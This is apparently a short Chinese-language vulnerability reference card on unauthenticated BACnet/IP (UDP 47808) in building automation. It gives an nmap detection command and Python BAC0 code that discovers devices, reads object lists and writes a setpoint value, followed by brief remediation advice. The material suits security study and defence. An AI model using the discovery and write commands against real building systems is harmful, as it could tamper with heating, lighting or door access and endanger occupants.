---
title: [ICS] BACnet 47808 楼控未授权
cve: -
severity: high
cvss: 7.5
product: 楼宇自控（HVAC / 门禁 / 照明）
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
BACnet/IP 走 UDP 47808，无认证，Who-Is 广播能发现全部设备，写属性可直接改温度/门禁状态。

## 检测
```bash
nmap -sU -p 47808 --script bacnet-info <target>
```

## 用 BAC0
```python
import BAC0
bacnet = BAC0.connect()
bacnet.whois()
devices = bacnet.devices
# 读对象列表
bacnet.read('12345 device 12345 objectList')
```

## 写入
```python
# 改设定值
bacnet.write('12345 analogValue 1 presentValue 30')
```

## 修复
```
BACnet/SC（安全连接）替代 BACnet/IP
网络分段
```
